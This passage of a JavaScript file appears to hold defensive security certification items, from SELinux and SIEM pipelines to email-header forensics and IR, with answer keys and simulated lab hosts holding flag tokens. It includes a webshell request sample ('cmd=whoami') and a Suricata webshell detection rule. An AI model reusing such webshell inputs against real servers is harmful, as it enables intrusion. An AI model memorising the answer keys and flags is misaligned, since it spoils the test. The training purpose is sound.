      answer: {
        type: "input",
        accepted: ["12"],
        explain:
          "Workload = 24 × 4 + 36 × 16 = 96 + 576 = 672 analyst-minutes. One analyst contributes 60 minutes in the hour, so 672 / 60 = 11.2 — you cannot staff a fifth of an analyst, so 12 analysts are required. Rounding down (11) leaves 12 minutes of work unhandled, which in a surge means spilled queue.",
      },
    },
    // ---- Q23 SELinux AVC ----
    {
      idx: 23,
      type: "mcq",
      domain: "System Hardening",
      points: 10,
      prompt:
        "nginx on RHEL serves /srv/www/site and logs:\n\navc: denied { read } for pid=2281 comm=\"nginx\" name=\"index.html\" dev=\"dm-0\" scontext=system_u:system_r:httpd_t:s0 tcontext=unconfined_u:object_r:default_t:s0 tclass=file\n\nWhat is the correct remediation?",
      options: [
        "chmod 777 /srv/www/site — make the content world-accessible",
        "Add a file-context mapping for /srv/www (semanage fcontext -a -t httpd_sys_content_t '/srv/www(/.*)?') and apply it with restorecon -Rv /srv/www",
        "setsebool -P httpd_can_network_connect on",
        "setenforce 0 until the next maintenance window",
      ],
      answer: { type: "mcq", idx: 1, explain: "The denial is MAC, not DAC: httpd_t cannot read files labeled default_t. The correct fix labels the tree httpd_sys_content_t persistently (semanage fcontext) and applies it with restorecon. chmod is irrelevant to SELinux, the network_connect boolean governs outbound connections from httpd, and setenforce 0 disables the entire policy to serve one directory." },
    },
    // ---- Q24 visibility gap ----
    {
      idx: 24,
      type: "mcq",
      domain: "SIEM & Detection Pipelines",
      points: 10,
      prompt:
        "Your ATT&CK coverage matrix shows the T1021 remote-services detections green across workstations and servers, but gray for the OT/ICS segment. Investigation shows the rules exist and pass tests; the SIEM ingest inventory lists zero log sources of any kind for that segment. What class of gap is this?",
      options: [
        "A detection-logic gap — the rules need rewriting for OT protocols",
        "A data-source (visibility) gap — the segment emits none of the telemetry the existing rules consume",
        "An alert-fatigue gap — OT alerts are being auto-suppressed",
        "A network-architecture gap — OT cannot generate Windows events by design",
      ],
      answer: { type: "mcq", idx: 1, explain: "The detections work and would fire on the right data; there simply is no data from the OT segment — a classic visibility gap that shows up as empty coverage cells. Closing it means onboarding sensors/forwarders (or protocol-aware gateways for OT), not rewriting rules. Gray coverage cells should always prompt the question 'missing logic or missing telemetry?' before anyone touches rule code." },
    },
    // ---- Q25 PRACTICAL SIEM collector missing source ----
    {
      idx: 25,
      type: "practical",
      domain: "SIEM & Detection Pipelines",
      points: 30,
      prompt: "PRACTICAL LAB — restore the blind detection: find the missing source.",
      practical: {
        brief:
          "A 02:14 pipeline deploy broke collection for one DMZ web server, and a webshell detection has been blind for hours. You are the detection engineer on call, working from det-eng-01. The collector host holds the source-level detail and the restore record.",
        task:
          "Identify the missing source in the pipeline, connect to the SIEM collector to confirm the cause, and recover the source-bundle token from the restore notes.",
        format: "rtd{snake_case_words}",
        env: {
          host: "det-eng-01",
          user: "deteng",
          os: "Ubuntu 22.04",
          motd: "Detection engineering console — pipeline coverage",
          files: {
            "/home/deteng/pipeline/README.md": `Pipeline coverage console
- Expected per-source EPS and current status: sources.csv
- A DMZ web server stopped reporting after the 02:14 config deploy.
- Check pipeline stats from this console, then connect to the collector for
  source-level detail: ssh logsvc@siem-collector-02
`,
            "/home/deteng/pipeline/sources.csv": `source,epsw,status
fluentd:ws-fleet,1840,ok
fluentd:dmz-web01,420,ok
fluentd:dmz-web02,410,ok
fluentd:dmz-web03,0,MISSING since 02:14
sysmon:dc-01,260,ok
sysmon:dc-02,255,ok
`,
            "/home/deteng/pipeline/detection-gap.md": `Detection at risk: WEB-DS-118 (webshell POST patterns) — relies on
fluentd:dmz-web03 nginx access logs. Blind since 02:14.
Runbook: on the collector check: filebeat status
The restored config and the source bundle token are recorded in the
collector's restore notes.
`,
            "/home/deteng/.bash_history": `pipeline stats
ssh logsvc@siem-collector-02
filebeat status
exit
pipeline stats
`,
            "/home/deteng/pipeline/coverage-manifest.yaml": `# expected pipeline coverage (managed by detection-as-code)
sources:
  - fluentd:ws-fleet
  - fluentd:dmz-web01
  - fluentd:dmz-web02
  - fluentd:dmz-web03      # required by WEB-DS-118
  - sysmon:dc-01
  - sysmon:dc-02
`,
          },
          commands: {
            "pipeline stats": `pipeline stats (det-eng-01 -> siem-broker-01)
source               eps     lag    status
fluentd:ws-fleet     1840    2s     ok
fluentd:dmz-web01    420     1s     ok
fluentd:dmz-web02    410     3s     ok
fluentd:dmz-web03    0       --     MISSING (last event 02:13:58Z)
sysmon:dc-01         260     1s     ok
sysmon:dc-02         255     2s     ok
`,
          },
          systems: [
            {
              host: "siem-collector-02",
              user: "logsvc",
              os: "Ubuntu 22.04",
              motd: "siem-collector-02 — log shipping host (logsvc)",
              files: {
                "/etc/filebeat/filebeat.yml": `filebeat.inputs:
  - type: log
    enabled: true
    paths:
      - /var/log/nginx/access.log      # dmz-web01, dmz-web02
      # - /var/log/nginx/access-u.log  # dmz-web03 (commented out by deploy 02:14)
output.logstash:
  hosts: ["siem-broker-01.internal:5044"]
`,
                "/var/log/filebeat/filebeat.log": `2024-11-14T02:14:02Z INFO   Input 'log' stopped for /var/log/nginx/access-u.log
2024-11-14T02:14:02Z INFO   Filebeat is going to stop the input for /var/log/nginx/access-u.log
2024-11-14T06:00:11Z INFO   config reloaded: access-u.log harvester re-enabled (restore-4620)
`,
                "/home/logsvc/restore-notes.md": `RESTORE RECORD — source fluentd:dmz-web03 (ticket PIPE-4620)
Cause: the 02:14 deploy disabled the access-u.log input in filebeat.yml
(the line was commented out and missed in review).
Fix: harvester re-enabled and backfill replayed from the on-disk buffer.
The recovered source bundle token for the platform record:
rtd{missing_source_restored}
Follow-up: the deploy pipeline now validates input paths against the
coverage manifest before shipping.
`,
              },
              commands: {
                "filebeat status": `filebeat status (siem-collector-02)
  harvester /var/log/nginx/access.log     RUNNING  (dmz-web01, dmz-web02)
  harvester /var/log/nginx/access-u.log   RUNNING  (dmz-web03, restored 06:00:11Z, backlog 4h12m)
  output siem-broker-01.internal:5044     CONNECTED
see /home/logsvc/restore-notes.md for the restore record.
`,
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{missing_source_restored}"],
        explain:
          "pipeline stats shows fluentd:dmz-web03 at zero EPS since 02:14 — the source WEB-DS-118 depends on. On siem-collector-02, filebeat status and the filebeat.yml show the 02:14 deploy commented out the access-u.log input. The restore record on the collector documents the fix and carries the source bundle token.",
      },
    },
    // ---- Q26 intelligence cycle ----
    {
      idx: 26,
      type: "mcq",
      domain: "Threat Intelligence",
      points: 10,
      prompt:
        "Your CTI team disseminates a weekly actor report. Consumers reply that most indicators in the report decayed within three weeks, and the analysts who produced it revise their collection requirements accordingly. Which phase of the intelligence cycle is being exercised?",
      options: [
        "Dissemination — the report has been distributed, which ends the cycle",
        "Evaluation and feedback — consumer outcomes flow back to re-prioritize collection and analysis",
        "Planning and direction — the requirement change restarts the cycle from scratch with no feedback value",
        "Processing and exploitation — raw indicators are being converted to machine format",
      ],
      answer: { type: "mcq", idx: 1, explain: "The intelligence cycle closes with evaluation and feedback: how recipients used the product, what aged out, what was actionable. That feedback is what makes the next planning phase smarter — it is not merely restarting. Indicator decay (the three-week observation) is the classic technical-intel finding that feedback loops exist to capture." },
    },
    // ---- Q27 eradication multi ----
    {
      idx: 27,
      type: "multi",
      domain: "Incident Response",
      points: 10,
      prompt:
        "A domain-wide intrusion is confirmed: phishing entry, credential theft, lateral movement, and a golden-ticket signature in the logs. Which THREE actions belong to the ERADICATION phase (as opposed to recovery or remediation)?",
      options: [
        "Reimaging patient zero and every host with confirmed implant execution",
        "Rotating the krbtgt account password twice, with proper inter-DC replication spacing between rotations",
        "Removing webshells, rogue scheduled tasks, and unauthorized accounts and SSH keys the attacker created",
        "Restoring encrypted file shares from backup into production while the intrusion scope is still being established",
        "Deploying the vendor patch for the exploited edge-device CVE",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 2],
        explain:
          "Eradication removes the attacker's presence and ability to return: reimaging infected hosts, invalidating forged-ticket material (the double krbtgt rotation), and stripping every persistence mechanism found. Restoring from backup is recovery and is unsafe before eradication completes; patching the entry vector is remediation/hardening that prevents re-entry but does not remove current presence.",
      },
    },
    // ---- Q28 KEV/EPSS triage ----
    {
      idx: 28,
      type: "mcq",
      domain: "Vulnerability Management",
      points: 10,
      prompt:
        "Three findings await the patch committee: (A) internal build server, CVSS 9.8, EPSS 0.01, not in the CISA KEV catalog; (B) internet-facing VPN appliance, CVSS 8.1, EPSS 0.62, listed in KEV; (C) internal file server, CVSS 7.5, EPSS 0.35, not in KEV. Which is patched first?",
      options: [
        "A — the highest CVSS score defines the greatest risk",
        "B — KEV listing confirms active exploitation and EPSS 0.62 indicates high near-term probability, on an internet-facing asset",
        "C — the lowest CVSS with meaningful EPSS is the hidden danger",
        "All three simultaneously — prioritization implies some will be neglected",
      ],
      answer: { type: "mcq", idx: 1, explain: "Severity (CVSS) measures impact if exploited; urgency comes from evidence of real-world exploitation. KEV listing is the strongest urgency signal available — these bugs are being exploited now — and EPSS 0.62 on an internet-facing asset compounds it. A's 9.8 on an internal, low-probability target is exactly the severity-vs-urgency confusion patch committees must unlearn." },
    },
    // ---- Q29 scenario: beacon interval ----
    {
      idx: 29,
      type: "scenario",
      domain: "Network Defense",
      points: 20,
      prompt: "HANDS-ON — derive the beacon interval from the Zeek connection log.",
      scenario: {
        brief:
          "You are writing a periodicity-based detection and need the implant's callback interval as a parameter. The Zeek conn.log excerpt below shows the implant's outbound TLS sessions (note the timestamps).",
        artifacts: [
          {
            name: "conn.log excerpt (zeek)",
            body: `#fields ts    uid        id.orig_h   id.resp_h     id.resp_p  duration  orig_bytes
1700516652.401664  CdxK1  10.44.20.17  203.0.113.24  443        1.02      1024
1700516912.719401  CdxK2  10.44.20.17  203.0.113.24  443        1.01      1024
1700517172.938777  CdxK3  10.44.20.17  203.0.113.24  443        1.03      1024
# (identical sessions continue at the same cadence for the capture window)`,
          },
        ],
        task:
          "Compute the beacon interval in seconds (round to the nearest integer) — the cadence parameter your detection will key on.",
        format: "The bare integer (seconds).",
      },
      answer: {
        type: "input",
        accepted: ["260"],
        explain:
          "The epoch deltas are 1700516912.719 − 1700516652.402 = 260.32s and 1700517172.939 − 1700516912.719 = 260.22s — a stable ~260-second beacon. Read the float precision carefully: transposing digits or dividing by the beacon count instead of the gap count (two gaps between three beacons) are the classic errors here.",
      },
    },
    // ---- Q30 Authentication-Results ----
    {
      idx: 30,
      type: "mcq",
      domain: "Email & Identity Defense",
      points: 10,
      prompt:
        "A message arrives with:\n\nAuthentication-Results: mx.nordwind-logistics.example;\n  spf=fail (domain of it-helpdesk@nordwind-l0gistics.example does not designate 203.0.113.44 as permitted sender) smtp.mailfrom=nordwind-l0gistics.example;\n  dkim=none (message not signed);\n  dmarc=fail action=quarantine header.from=nordwind-logistics.example\n\nWhich interpretation is correct?",
      options: [
        "DKIM failed because the signature did not validate against the declared domain",
        "The sender spoofed the nordwind-logistics.example From domain from unauthorized infrastructure; the message is unauthenticated and DMARC policy routes it to quarantine",
        "SPF failed for nordwind-logistics.example, which alone proves the mail is spoofed regardless of the other results",
        "The message passed DMARC because a quarantine action was recorded",
      ],
      answer: { type: "mcq", idx: 1, explain: "Read the pieces: the envelope domain is the lookalike nordwind-l0gistics.example (zero for 'o') which failed SPF from 203.0.113.44; there is no DKIM signature (dkim=none — absent, not failed); and the header From is your real domain, so DMARC fails with a quarantine action. The mail is a classic lookalike spoof — unauthenticated in every mechanism." },
    },
    // ---- Q31 malfind ----
    {
      idx: 31,
      type: "mcq",
      domain: "Forensics & Triage",
      points: 10,
      prompt:
        "Volatility 3 output from a live-incident memory capture:\n\nProcess: svchost.exe  Pid: 1184  Address: 0x3a00000\nVad Tag: VadS  Protection: PAGE_EXECUTE_READWRITE\n0x3a00000  4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00   MZ............\n\nWhat is the correct conclusion and next step?",
      options: [
        "A packed but legitimate copy of svchost is resident — whitelist the region and move on",
        "A PE payload is injected into a RWX region of svchost.exe — dump the region and subject it to static/dynamic analysis",
        "A new service was installed on the host and this is its binary",
        "The finding is benign because svchost legitimately maps MZ headers in RWX memory",
      ],
      answer: { type: "mcq", idx: 1, explain: "malfind flags exactly this signature: a read-write-execute VAD whose first bytes form an MZ/PE header — no legitimate module loads that way into svchost. The next step is dumping the region (vol.py -f <mem> windows.dumpfiles --pid 1184 or the malfind dump) so the payload can be analyzed. Nothing about it implies a service installation, and RWX+MZ in svchost is never the module's own mapping." },
    },
    // ---- Q32 MTTD improvement ----
    {
      idx: 32,
      type: "mcq",
      domain: "Purple Feedback Loops",
      points: 10,
      prompt:
        "A purple exercise executed T1003.001 (LSASS memory dump via comsvcs.dll). The EDR did raise an alert — but 40 minutes after execution, on a queue nobody was watching overnight. What is the correct engineering response?",
      options: [
        "Procure a second EDR product to cover the gap",
        "Mark the technique 'covered' in the matrix because the alert eventually fired",
        "Attack time-to-detect and time-to-triage: enable the earlier telemetry (e.g., Sysmon ProcessAccess events on lsass.exe) for the affected fleet and route the alert class to a staffed queue",
        "Re-run the identical test nightly until the alert fires faster on its own",
      ],
      answer: { type: "mcq", idx: 2, explain: "The exercise exposed two fixable latencies: detection lag (alert logic fired late or on late data — bring in the earlier data source) and routing lag (an overnight queue with no human). Both are engineering fixes. Marking the technique 'covered' because an alert eventually fired hides a 40-minute credential-dump window, and re-running the same test changes nothing about the pipeline." },
    },
    // ---- Q33 sigma logsource mismatch ----
    {
      idx: 33,
      type: "mcq",
      domain: "SOC Engineering",
      points: 10,
      prompt:
        "This Sigma rule has produced zero alerts in 30 days:\n\nlogsource:\n  product: windows\n  service: security\ndetection:\n  selection:\n    EventID: 4688\n    CommandLine|contains: 'vssadmin.exe'\n  condition: selection\n\nYou verify vssadmin ran multiple times on workstations. The SIEM's Windows workstation ingest is Sysmon Operational only (Event ID 1); the classic Security/4688 channel is not collected there. Why zero alerts?",
      options: [
        "The condition syntax requires 'selection | all' to join the two fields",
        "CommandLine|contains requires an exact-match pipeline transformation that is missing",
        "The rule's logsource (Security 4688) is not a collected data source on workstations — the equivalent Sysmon EID 1 telemetry is collected but the rule never asks for it",
        "vssadmin.exe executions are suppressed by the EDR before logging",
      ],
      answer: { type: "mcq", idx: 2, explain: "This is the logsource/data-source mismatch class of bug: the detection is logically correct against a channel that does not exist in your pipeline. Rewriting the rule to process_creation (Sysmon EID 1, mapping CommandLine identically) restores coverage. The condition join is already an implicit AND, contains needs no transformation, and EDR suppression would not explain a clean zero." },
    },
    // ---- Q34 cloud volatility ----
    {
      idx: 34,
      type: "mcq",
      domain: "Incident Response",
      points: 10,
      prompt:
        "An EC2 instance (root on EBS, application scratch data on the instance-store volume, suspected compromise, still running) must be preserved. What is the correct acquisition order?",
      options: [
        "Snapshot the EBS root volume first (largest artifact), then memory, then the instance store",
        "Capture memory, then instance-store (ephemeral) data, then EBS snapshots — most-volatile first, ending with the durable artifact",
        "Reboot the instance to clear any in-memory implant, then snapshot everything",
        "Terminate the instance after enabling termination protection — AWS preserves the volumes automatically",
      ],
      answer: { type: "mcq", idx: 1, explain: "Order of volatility in the cloud: RAM dies on stop/termination; the instance store dies with the instance (ephemeral, gone on stop — not just termination); EBS survives independently. Memory first, then instance-store capture (or a targeted copy of its live files), then EBS snapshots. Rebooting or terminating destroys the two most volatile classes — the worst possible 'preservation' move." },
    },
    // ---- Q35 PRACTICAL sudo root-only IR report ----
    {
      idx: 35,
      type: "practical",
      domain: "Forensics & Triage",
      points: 30,
      prompt: "PRACTICAL LAB — close CASE-1108: read the root-only final report.",
      practical: {
        brief:
          "Acquisition for CASE-1108 is complete; only case closure remains. The final incident report is root-only per policy, and the forensics SOP grants analysts exactly one elevated read command for closure purposes. Everything you need to justify and perform the read is in the case folder on forens-ws-02.",
        task:
          "Follow the IR SOP on forens-ws-02 to read the final report and recover the case closure token for the platform record.",
        format: "rtd{snake_case_words}",
        env: {
          host: "forens-ws-02",
          user: "foranalyst",
          os: "Ubuntu 22.04",
          motd: "Forensics workstation — CASE-1108 (evidence mode)",
          files: {
            "/home/foranalyst/case-1108/README-first.txt": `CASE-1108 — acquisition COMPLETE. Only closure remains.
The final incident report is root-only per policy:
  /root/ir/CASE-1108-final.md
The forensics SOP permits read-only elevation for case closure — check what
you are allowed to run (sudo -l), then read the report exactly as SOP allows.
The report contains the case closure token for the platform record.
`,
            "/home/foranalyst/case-1108/acquisition-log.txt": `2024-11-09T21:04Z  ws-fin-07  RAM   ws-fin-07.mem   sha256 9f31...c4a2  VERIFIED
2024-11-09T21:40Z  ws-fin-07  DISK  ws-fin-07.E01   sha256 71bd...0e19  VERIFIED
2024-11-09T23:15Z  re-verification of working copies vs sealed originals  OK
`,
            "/home/foranalyst/case-1108/vol-summary.txt": `Volatility 3 summary — ws-fin-07.mem
pslist   : explorer.exe pid 2284 (suspicious parent chain)
malfind  : 1 RWX region @0x1f00000 in explorer.exe (MZ header) -> dumped
netscan  : TLS sessions to 10.66.3.44:443 at 30s periodicity
full malfind detail can be re-run: vol.py -f ws-fin-07.mem windows.malfind
`,
            "/home/foranalyst/case-1108/mft-notes.md": `MFT walk (ws-fin-07.E01):
$SI write times on 4 stager files predate the OS install date (timestomped);
$FN + USN create timestamps = 2024-11-08 23:5x — consistent with the malfind timeline.
One Security-log clear event (1102) at 2024-11-09 02:14.
`,
            "/opt/ir/shared/chain-of-custody.md": `CHAIN OF CUSTODY — CASE-1108
1. 2024-11-09 21:04  T. Olsen   RAM acquired, hashed, sealed
2. 2024-11-09 21:40  T. Olsen   Disk acquired, hashed, sealed
3. 2024-11-09 22:00  T. Olsen -> K. Asadi   transfer of sealed originals (signed)
4. 2024-11-14 09:00  closure review scheduled (final report root-only)
`,
          },
          commands: {
            "sudo -l": `Matching Defaults entries for foranalyst on forens-ws-02:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:...
User foranalyst may run the following commands on forens-ws-02:
    (root) NOPASSWD: /bin/cat
`,
            "sudo cat /root/ir/CASE-1108-final.md": `CASE-1108 — FINAL INCIDENT REPORT (root-only distribution)
Root cause  : vendor remote-access appliance exploitation (CVE-2021-44228,
              log4j-core 2.14.1 embedded in the appliance), credential access,
              lateral movement to ws-fin-07.
Impact      : 2 hosts; approx 1.4 GB staged; audit log cleared once (1102).
Eradication : appliance rebuilt on fixed firmware, krbtgt rotated twice,
              ws-fin-07 reimaged, all user credentials rotated.
Case closure token (enter on the platform to close the practical):
rtd{root_report_recovered}
`,
            "vol.py -f ws-fin-07.mem windows.malfind": `Volatility 3 Foundation 2.7.0
PID    Process       Address     Tag   Protection              MZ
2284   explorer.exe  0x1f00000   VadS  PAGE_EXECUTE_READWRITE  MZ....
2284   explorer.exe  0x1f00000 -> dumped to explorer.exe.0x1f00000.dmp
        (sha256 4a77...12c3, queued for static analysis)
`,
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{root_report_recovered}"],
        explain:
          "The SOP grants a cat-only sudo read: sudo -l shows (root) NOPASSWD: /bin/cat, and the README names the report path. Running 'sudo cat /root/ir/CASE-1108-final.md' yields the final report with the case closure token — the exact elevated read the SOP permits, nothing more.",
      },
    },
    // ---- Q36 TLS inspection limits ----
    {
      idx: 36,
      type: "mcq",
      domain: "Network Defense",
      points: 10,
      prompt:
        "After routing corporate mobile traffic through a TLS-inspecting proxy (corporate root CA distributed and trusted), the finance mobile app fails with a certificate-validation error, while browsers on the same device work normally. Why?",
      options: [
        "The app uses certificate pinning — it validates against an embedded/known certificate and rejects the proxy's re-signed certificate regardless of the installed CA",
        "The app requires an Extended Validation certificate and the proxy issues a DV certificate",
        "The proxy is stripping the TLS SNI extension, confusing the app",
        "The app uses HTTP/3 over QUIC, which proxies cannot forward",
      ],
      answer: { type: "mcq", idx: 0, explain: "Browsers trust the corporate CA, so the intercepting proxy's forged chain validates for them. Pinned applications carry their own trust anchor (or key hash) for the server certificate and fail closed the moment the certificate differs — that is the designed anti-MITM behavior. The standard outcomes are a bypass policy for that app's traffic or accepting reduced visibility on it." },
    },
    // ---- Q37 CTI value multi ----
    {
      idx: 37,
      type: "multi",
      domain: "Threat Intelligence",
      points: 10,
      prompt:
        "Leadership is questioning the CTI program's budget. Which THREE demonstrated uses constitute genuine, risk-reducing value from a threat-intelligence capability?",
      options: [
        "Permanently blocking every historic IOC IP ever published in the team's reports",
        "Prioritizing patching using curated KEV and EPSS context mapped to the estate",
        "Producing annual compliance attestation paperwork from intel-program spending",
        "Feeding actor TTPs into the detection-engineering backlog as new use cases",
        "Supplying realistic threat injects for IR tabletop exercises based on current actor behavior",
      ],
      answer: {
        type: "multi",
        idxs: [1, 3, 4],
        explain:
          "Intelligence reduces risk when it changes decisions: what gets patched first (KEV/EPSS-driven), what detections get built (TTP-driven use cases), and how responders rehearse (realistic injects). Indiscriminate permanent IP blocking pollutes blocklists and causes false positives as infrastructure is recycled, and compliance paperwork documents spend without reducing risk.",
      },
    },
    // ---- Q38 ASR rules ----
    {
      idx: 38,
      type: "mcq",
      domain: "System Hardening",
      points: 10,
      prompt:
        "A user opens a weaponized XLSM: Excel spawns cmd.exe, which downloads and runs a stager. Which Microsoft Defender Attack Surface Reduction (ASR) rule blocks this exact chain at the spawn step?",
      options: [
        "Block all Office applications from creating child processes",
        "Block Win32 API calls from Office macros",
        "Block executable files from running unless they meet a prevalence, age, or trusted list criterion",
        "Block process creations originating from PSExec and WMI commands",
      ],
      answer: { type: "mcq", idx: 0, explain: "The observed chain is Office → child process (cmd.exe), which the 'Block all Office applications from creating child processes' rule exists to sever. The Win32-API rule constrains specific API calls from macro code (a different vector), the prevalence rule targets the downloaded stager at execution time, and the PSExec/WMI rule addresses remote-execution tooling rather than local macro spawn chains." },
    },
    // ---- Q39 scenario: header forensics ----
    {
      idx: 39,
      type: "scenario",
      domain: "Email & Identity Defense",
      points: 20,
      prompt: "HANDS-ON — prove the mail did not originate from the customer's mail system.",
      scenario: {
        brief:
          "A 'Havbrunn Billing' phishing wave hit the finance team. You must justify a takedown request to the hosting provider with the single strongest header-based proof of non-origin.",
        artifacts: [
          {
            name: "phishing .eml headers (excerpt)",
            body: `Authentication-Results: mx.havbrunn.example;
  spf=pass (sender IP is 198.51.100.77) smtp.mailfrom=havbrunn-billing.example;
  dkim=none; dmarc=fail (p=reject) header.from=havbrunn.example
From: "Havbrunn Billing" <billing@havbrunn.example>
Reply-To: invoices@havbrunn-billing.example
Return-Path: <bounce@havbrunn-billing.example>
Received: from mx.havbrunn.example (10.20.30.44)
  by mail-hub.havbrunn.example with ESMTP id 4Xy2; Thu, 14 Nov 2024 08:13:02 +0100
Received: from vps-77.dsink.example (198.51.100.77)
  by mx.havbrunn.example with ESMTP id 9Qq1; Thu, 14 Nov 2024 08:12:59 +0100`,
          },
        ],
        task:
          "Select the element that most strongly proves the message did not originate from Havbrunn's own mail infrastructure.",
        format: "One option below.",
      },
      options: [
        "The spf=pass result — it proves the sending IP was authorized by the sending domain",
        "The earliest Received header records injection from vps-77.dsink.example (198.51.100.77), infrastructure with no relationship to Havbrunn, and the envelope (Return-Path) domain is a lookalike the attacker controls",
        "The dkim=none result — Havbrunn never sends unsigned mail, so absence of a signature alone proves spoofing",
        "The dmarc=fail with p=reject — the receiving system should have rejected the message, proving it was forged after the fact",
      ],
      answer: { type: "mcq", idx: 1, explain: "The bottom-most (earliest) Received header is the true injection point: an unrelated VPS, not Havbrunn's MX fleet — and the envelope domain havbrunn-billing.example is the attacker's lookalike, which is also why SPF 'passed' (it authorized the attacker's own domain) while DMARC failed on alignment. dkim=none alone proves nothing (unsigned mail exists), and a p=reject policy outcome describes the verdict, not the origin." },
    },
    // ---- Q40 parsing failure ----
    {
      idx: 40,
      type: "mcq",
      domain: "SIEM & Detection Pipelines",
      points: 10,
      prompt:
        "Your ingest pipeline drops 12% of firewall events to the dead-letter queue. The parser uses SYSLOGTIMESTAMP for the timestamp field; failing lines look like:\n\n2024-11-14T02:13:22Z fw-dmz-01 suricata[22891]: [1:2402000:4] ET TROJAN C2 traffic\n\nWhat is the root cause?",
      options: [
        "The GREEDYDATA field cannot absorb bracketed rule IDs",
        "The devices emitting RFC3339/ISO-8601 timestamps do not match the SYSLOGTIMESTAMP pattern, so extraction fails on those senders",
        "The WORD pattern cannot match the string 'suricata'",
        "The pipeline is dropping events because of a licensing ceiling",
      ],
      answer: { type: "mcq", idx: 1, explain: "SYSLOGTIMESTAMP expects 'Nov 14 02:13:22' style syslog timestamps, not ISO-8601 — the subset of devices configured to emit RFC3339 fails extraction consistently, which is exactly what a stable 12% dead-letter rate indicates. The other fields (WORD for suricata, GREEDYDATA for the rest) handle the sample fine, and a license ceiling would throttle by volume, not by sender type." },
    },
    // ---- Q41 STIX pattern ----
    {
      idx: 41,
      type: "mcq",
      domain: "Threat Intelligence",
      points: 10,
      prompt:
        "A STIX pattern from a partner feed reads:\n\n[domain-name:value = 'cdn-sync.nordwind-logistics.example' OR ipv4-addr:value = '10.66.3.44']\n\nWhich observed data satisfies the pattern?",
      options: [
        "An observed-data object referencing the domain www.nordwind-logistics.example (same registrable domain)",
        "An observed-data object referencing the IP address 10.66.3.45",
        "An observed-data object referencing either the exact domain cdn-sync.nordwind-logistics.example or the exact IP 10.66.3.44 — either branch suffices",
        "An observed-data object referencing both values — the OR requires both to be present",
      ],
      answer: { type: "mcq", idx: 2, explain: "STIX patterns are exact-value expressions joined by boolean operators: OR means a single matching branch satisfies the whole pattern, so either the exact domain or the exact IP qualifies. Subdomains and adjacent IPs do not match (no wildcard semantics), and treating OR as AND is the classic misreading that silently breaks indicator matching." },
    },
    // ---- Q42 scenario: suricata rule ----
    {
      idx: 42,
      type: "scenario",
      domain: "Network Defense",
      points: 20,
      prompt: "HANDS-ON — explain why the webshell rule never fired.",
      scenario: {
        brief:
          "An analyst swears the webshell channel was visible on the wire, yet the custom Suricata rule below produced zero alerts. You have the rule and the sensor's session record for the observed traffic.",
        artifacts: [
          {
            name: "suricata rule (local.rules)",
            body: `alert http $EXTERNAL_NET any -> $HOME_NET $HTTP_PORTS (msg:"WEB-EXPLOIT webshell command channel"; flow:established,to_server; http.method; content:"POST"; http.uri; content:"/gallery/upload.php"; http.request_body; content:"cmd="; nocase; classtype:web-application-attack; sid:9010023; rev:2;)`,
          },
          {
            name: "sensor session record (observed)",
            body: `time        src            dst           proto  port  info
11:47:05    203.0.113.8    10.66.5.11    TCP    443   TLS session, SNI: dmz-web03.nordwind-logistics.example
                                     payload (from decrypted test harness): POST /gallery/upload.php body "cmd=whoami"
bytes_out   412 MB   cadence: 6m18s`,
          },
        ],
        task: "Determine why the rule did not alert on this traffic.",
        format: "One option below.",
      },
      options: [
        "The URI does not match — the rule requires /gallery/uploader.php",
        "The flow direction is inverted — to_server is wrong for this traffic",
        "The traffic is TLS on 443 and the rule is an http-app-layer rule on $HTTP_PORTS (80) — without decryption the http.* keywords cannot see the method, URI or body at all",
        "The sid 9010023 collides with an ET-open rule, disabling this one",
      ],
      answer: { type: "mcq", idx: 2, explain: "The rule inspects cleartext HTTP on $HTTP_PORTS; the observed channel is TLS on 443, so from the sensor's perspective there is no HTTP layer to match — method, URI and request-body keywords all see ciphertext. The decrypted harness view is exactly what the sensor lacks. Remediation requires TLS decryption (proxy or sensor) plus the rule handling 443, or better, host-side detection on the decrypted request." },
    },
    // ---- Q43 credentialed scans ----
    {
      idx: 43,
      type: "mcq",
      domain: "Vulnerability Management",
      points: 10,
      prompt:
        "Which of the following findings can ONLY be produced by credentialed (authenticated) scanning?",
      options: [
        "TCP port 3389 exposed on an internet-facing host",
        "An SSH private key stored world-readable in /home/ops/.ssh on a Linux server",
        "The nginx version disclosed in the HTTP Server response header",
        "A weak TLS cipher suite negotiated on the public HTTPS endpoint",
      ],
      answer: { type: "mcq", idx: 1, explain: "File permission checks require logging into the host and reading the filesystem — the defining capability of authenticated scanning. Exposed ports, banner versions, and negotiated cipher suites are all observable from the network without credentials, which is why uncredentialed scans systematically over- and under-report: they see banners, not installed state." },
    },
    // ---- Q44 OAuth illicit consent ----
    {
      idx: 44,
      type: "mcq",
      domain: "Email & Identity Defense",
      points: 10,
      prompt:
        "The audit log shows a user granted the third-party app 'GraphMailReader' consent to Mail.Read and offline_access; the publisher is unverified. Days later, mailbox contents are accessed from a foreign IP via a refresh token. What is the most effective immediate containment?",
      options: [
        "Force a password reset for the user — new credentials invalidate the attacker's access",
        "Revoke the OAuth grant (and its refresh tokens) for the app tenant-wide, then audit mailbox access since grant time",
        "Block the foreign IP range at the perimeter firewall",
        "Disable the user's mailbox pending investigation",
      ],
      answer: { type: "mcq", idx: 1, explain: "This is the illicit-consent-grant pattern: the attacker holds an OAuth token pair, not the user's password — password resets change nothing about the grant. Revoking the consent (removing the service principal's grants and invalidating refresh tokens) cuts the channel, tenant-wide revocation catches other victims of the same app, and the follow-up audit bounds the exposure. IP blocking and mailbox disabling are easily bypassed and disruptive respectively." },
    },
    // ---- Q45 PRACTICAL firewall ruleset audit ----
    {
      idx: 45,
      type: "practical",
      domain: "Network Defense",
      points: 30,
      prompt: "PRACTICAL LAB — recert the DMZ ruleset and name the weakest rule.",
      practical: {
        brief:
          "Quarterly firewall recertification is due, and the DMZ forwarding ruleset has accreted five years of change history. You are the network engineer auditing fw-mgr-01. One rule is dramatically broader than its comment justifies — the remediation plan names it and carries the recert token.",
        task:
          "Audit the DMZ ruleset on fw-mgr-01, identify the weakest rule, and recover the recert token from the security architect's remediation plan.",
        format: "rtd{snake_case_words}",
        env: {
          host: "fw-mgr-01",
          user: "neteng",
          os: "Ubuntu 22.04",
          motd: "Firewall audit console — DMZ ruleset recert 2024-11",
          files: {
            "/etc/fw/dmz-ruleset.conf": `# DMZ ruleset (iptables-save) — recert 2024-11
*filter
